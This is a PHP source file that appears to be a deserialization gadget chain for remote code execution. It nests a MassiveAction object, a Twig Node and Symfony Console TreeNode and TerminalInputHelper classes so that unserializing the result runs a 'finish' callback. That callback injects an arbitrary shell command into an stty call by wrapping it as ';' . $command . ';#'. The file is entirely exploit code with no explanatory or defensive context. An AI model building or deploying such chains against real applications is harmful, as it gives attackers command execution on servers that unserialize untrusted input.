<?php

namespace
{
    class MassiveAction
    {
        private $identifier = 0;
        private $fields_to_remove_when_reload;

        public function __construct($command)
        {
            $this->fields_to_remove_when_reload = [
                new \Twig\Node\Node($command)
            ];
        }
    }
}

namespace Twig\Node
{
    class Node
    {
        protected $nodes;
        protected $attributes = [];

        public function __construct($command)
        {
            $this->nodes = new \Symfony\Component\Console\Helper\TreeNode($command);
        }
    }
}

namespace Symfony\Component\Console\Helper
{
    class TreeNode
    {
        private $value = 'x';
        private $children;

        public function __construct($command)
        {
            $this->children = [[new TerminalInputHelper($command), 'finish']];
        }
    }

    class TerminalInputHelper
    {
        private $withStty = true;
        private $initialState;

        public function __construct($command)
        {
            $this->initialState = ';' . $command . ';#';
        }
    }
}
